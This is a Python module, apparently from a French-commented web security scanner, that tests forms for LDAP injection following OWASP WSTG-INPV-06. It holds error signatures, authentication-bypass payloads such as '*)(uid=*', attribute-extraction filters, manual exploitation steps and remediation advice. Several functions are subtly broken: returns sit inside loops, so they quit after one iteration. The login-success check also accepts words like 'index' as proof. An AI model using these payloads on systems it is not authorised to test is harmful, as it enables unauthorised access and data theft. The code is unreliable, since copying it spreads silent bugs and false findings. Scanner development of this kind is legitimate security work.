# modules/inpv/inpv_06.py
"""
WSTG-INPV-06: Testing for LDAP Injection
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import re
import asyncio
import urllib.parse
from typing import List, Dict, Optional
from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_INPV_06(BaseModule):
    """
    Module de test pour les injections LDAP
    Détecte les vulnérabilités dans les requêtes d'annuaire LDAP
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "LDAP Injection"
        self.wstg_id = "WSTG-INPV-06"
        self.description = "Test for LDAP injection vulnerabilities in directory services"

        # Payloads LDAP
        self.payloads = load_payloads('ldap_injection.txt')

        # Caractères spéciaux LDAP
        self.ldap_specials = ['*', '(', ')', '&', '|', '!', '=', '<', '>', '~', ':']

        # Signatures d'erreurs LDAP
        self.error_signatures = [
        'javax.naming.NameNotFoundException',
        'LDAPException',
        'com.sun.jndi.ldap',
        'javax.naming.directory',
        'LDAPSearchException',
        'LDAP error code',
        'Invalid DN syntax',
        'malformed filter',
        'Unbalanced parentheses',
        'Bad search filter',
        'LDAP injection',
        'ldap_search(): Search:',
        'Bad filter',
        'err=0x51',
        'error code 49',
        'data 52e',
        'data 525',
        'data 530',
        'data 531',
        'data 532',
        'data 533'
        ]

        # Attributs LDAP communs
        self.common_attributes = [
        'cn', 'sn', 'uid', 'mail', 'givenName', 'displayName',
        'sAMAccountName', 'userPrincipalName', 'memberOf',
        'objectClass', 'distinguishedName', 'department',
        'title', 'telephoneNumber', 'mobile', 'postalCode'
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des injections LDAP
        """
        self.logger.info(f" Scan LDAP Injection sur {self.target}")

        try:
            # 1. Trouver les points d'entrée (login, recherche)
            entry_points = await self._find_entry_points()
            self.logger.info(f" {len(entry_points)} points d'entrée LDAP potentiels")

            # 2. Tester chaque point
            for point in entry_points:
                await self._test_ldap(point)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Contournement d'authentification et extraction
        """
        self.logger.info(f" Exploitation LDAP sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            # Tenter un contournement d'authentification
            bypass_success = await self._attempt_auth_bypass(vuln)

            # Tenter une extraction d'attributs
            extracted = await self._extract_ldap_data(vuln)

            if bypass_success or extracted:
                vuln.confirmed = True
                vuln.severity = Severity.CRITICAL
                vuln.cvss = 9.0
                vuln.auth_bypass = bypass_success
                vuln.extracted_data = extracted
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)

                return confirmed

    async def _find_entry_points(self) -> List[Dict]:
        """
        Trouve les points d'entrée LDAP (login, search)
        """
        entry_points = []

        # Pages communes d'authentification
        auth_pages = ['/login', '/signin', '/auth', '/ldap', '/users/search']

        async def check_page(page):
            url = urllib.parse.urljoin(self.target, page)
            try:
                response, status, headers = await asyncio.wait_for(
                    self.http.get(url), timeout=5)
                if status == 200:
                    forms = self._extract_forms(response)
                    for form in forms:
                        fields = form.get('fields', [])
                        ldap_fields = []
                        for field in fields:
                            field_name = field.get('name', '').lower()
                            if any(x in field_name for x in ['user', 'name', 'cn', 'uid', 'mail']):
                                ldap_fields.append(field)
                        if ldap_fields:
                            entry_points.append({
                            'url': form['action'],
                            'method': form['method'],
                            'fields': ldap_fields,
                            'type': 'auth'
                            })
            except Exception:
                pass

        await asyncio.gather(*[check_page(p) for p in auth_pages], return_exceptions=True)

        return entry_points

    async def _test_ldap(self, point: Dict):
        """
        Teste un point d'entrée pour LDAP injection
        """
        url = point['url']
        method = point.get('method', 'POST')
        fields = point['fields']

        for field in fields:
            field_name = field['name']

            # Tester avec différents payloads
            for payload in self.payloads[:15]:
                try:
                    data = self._build_form_data(fields, {field_name: payload})

                    if method.upper() == 'POST':
                        response, status, headers = await asyncio.wait_for(
                            self.http.post(url, data=data), timeout=5)
                    else:
                        response, status, headers = await asyncio.wait_for(
                            self.http.get(url, params=data), timeout=5)

                    # Vérifier les signes d'injection
                    if self._is_ldap_error(response):
                        vuln = Vulnerability(
                            id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                            name="LDAP Injection",
                            description=f"Parameter '{field_name}' is vulnerable to LDAP injection",
                            severity=Severity.HIGH,
                            cvss=7.5,
                            url=url,
                            parameter=field_name,
                            method=method,
                            payload=payload,
                            evidence=self._extract_error(response),
                            solution=self._get_solution(),
                            references=[
                                "https://owasp.org/www-community/attacks/LDAP_Injection",
                                "https://portswigger.net/web-security/ldap-injection"
                            ]
                        )
                        self.vulnerabilities.append(vuln)
                        break

                except Exception as e:
                    self.logger.debug(f"Erreur test LDAP {field_name}: {e}")

    def _is_ldap_error(self, response: str) -> bool:
        """
        Vérifie si la réponse contient une erreur LDAP
        """
        response_lower = response.lower()
        for signature in self.error_signatures:
            if signature.lower() in response_lower:
                return True
        return False

    async def _attempt_auth_bypass(self, vuln: Vulnerability) -> bool:
        """
        Tente un contournement d'authentification
        """
        url = vuln.url
        param = vuln.parameter

        # Payloads de contournement
        bypass_payloads = [
        '*',
        '*)(uid=*',
        '*)(|(uid=*',
        'admin*',
        'admin*)((|userPassword=*)',
        '*)(uid=*))(|(uid=*',
        'admin)(&)',
        '*)(&',
        '*)(uid=*))(&(uid=*'
        ]

        for payload in bypass_payloads:
            try:
                # Simuler une requête de login
                data = {param: payload, 'password': 'anything'}
                response, status, headers = await self.http.post(url, data=data)

                # Vérifier si on est connecté
                if self._is_authenticated(response):
                    return True

            except Exception as e:
                continue

            return False

    async def _extract_ldap_data(self, vuln: Vulnerability) -> Optional[List[str]]:
        """
        Tente d'extraire des attributs LDAP
        """
        url = vuln.url
        param = vuln.parameter
        extracted = []

        # Tenter d'extraire différents attributs
        for attr in self.common_attributes[:5]: # Limiter
            # Payload pour extraire un attribut spécifique
            payload = f"*)({attr}=*))(|({attr}=*"

            try:
                data = {param: payload}
                response, status, headers = await self.http.post(url, data=data)

                # Chercher des valeurs d'attributs dans la réponse
                matches = re.findall(rf'{attr}[:=]\s*([^\s<>\n\r]+)', response, re.IGNORECASE)
                if matches:
                    extracted.extend([f"{attr}: {m}" for m in matches[:5]])

            except Exception as e:
                continue

            return extracted if extracted else None

    def _is_authenticated(self, response: str) -> bool:
        """
        Vérifie si la réponse indique une authentification réussie
        """
        success_indicators = [
        'welcome', 'dashboard', 'profile', 'logout',
        'logged in', 'authenticated', 'session',
        'success', 'redirect', 'index'
        ]
        response_lower = response.lower()
        for indicator in success_indicators:
            if indicator in response_lower:
                return True
                return False

    def _extract_forms(self, html: str) -> List[Dict]:
        """
        Extrait les formulaires du HTML
        """
        import re
        forms = []

        form_pattern = r'<form.*?</form>'
        input_pattern = r'<input.*?>'

        for form_html in re.findall(form_pattern, html, re.DOTALL | re.IGNORECASE):
            method_match = re.search(r'method=["\'](.*?)["\']', form_html, re.IGNORECASE)
            action_match = re.search(r'action=["\'](.*?)["\']', form_html, re.IGNORECASE)

            fields = []
            for input_html in re.findall(input_pattern, form_html, re.IGNORECASE):
                name_match = re.search(r'name=["\'](.*?)["\']', input_html, re.IGNORECASE)
                type_match = re.search(r'type=["\'](.*?)["\']', input_html, re.IGNORECASE)

                if name_match:
                    fields.append({
                    'name': name_match.group(1),
                    'type': type_match.group(1) if type_match else 'text'
                    })

                    forms.append({
                    'action': action_match.group(1) if action_match else self.target,
                    'method': method_match.group(1).upper() if method_match else 'GET',
                    'fields': fields
                    })

                    return forms

    def _build_form_data(self, fields: List[Dict], overrides: Dict) -> Dict:
        """
        Construit les données de formulaire
        """
        data = {}
        for field in fields:
            name = field['name']
            if name in overrides:
                data[name] = overrides[name]
            else:
                data[name] = 'test'
                return data

    def _extract_error(self, response: str) -> str:
        """
        Extrait le message d'erreur LDAP
        """
        for signature in self.error_signatures:
            if signature in response:
                # Extraire la ligne contenant l'erreur
                lines = response.split('\n')
                for line in lines:
                    if signature in line:
                        return line.strip()[:200]
                        return response[:200]

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': f"Vérification manuelle LDAP Injection sur {vuln.parameter}",
        'steps': [
        f"1. Accédez au formulaire de login: {vuln.url}",
        f"2. Dans le champ {vuln.parameter}, essayez: *",
        "3. Résultat: Si vous êtes connecté, l'injection est confirmée",
        "4. Essayez aussi: admin*",
        "5. Test avancé: *)(uid=*))(|(uid=*",
        "6. Avec mot de passe: *))(|(userPassword=*"
        ],
        'ldap_examples': """
        # Connexion avec n'importe quel utilisateur
        username: *
        password: anything

        # Connexion avec admin
        username: admin*
        password: anything

        # Contournement complexe
        username: *)(uid=*))(|(uid=*
        password: anything

        # Extraction d'attributs
        username: *)(cn=*))(|(cn=*
        """,
        'tools': [
        "ldapsearch: ldapsearch -x -H ldap://target -b 'dc=domain,dc=com' '(uid=admin)'",
        "JXplorer (GUI)",
        "Apache Directory Studio"
        ],
        'risk': "Contournement d'authentification, extraction d'annuaire, escalade de privilèges",
        'impact': "Accès non autorisé, fuite d'informations utilisateur"
        }

    def _get_solution(self) -> str:
        """
        Retourne la solution pour corriger la vulnérabilité
        """
        return """
        Pour corriger les injections LDAP:

        1. Échappement des caractères spéciaux:
        - Échapper: * ( ) & | ! = < > ~ :
        - Utiliser des fonctions d'échappement comme ldap_escape()

        2. Validation des entrées:
        - Liste blanche des caractères autorisés
        - Limiter la longueur des entrées
        - Rejeter les entrées contenant des opérateurs LDAP

        3. Requêtes paramétrées:
        - Utiliser des API LDAP qui supportent les paramètres
        - Éviter la concaténation de chaînes

        4. Authentification robuste:
        - Ne pas exposer les erreurs LDAP
        - Messages d'erreur génériques
        - Comptes de service avec privilèges minimaux

        5. Tests:
        - Scanner régulièrement
        - Tests manuels sur les formulaires d'authentification
        """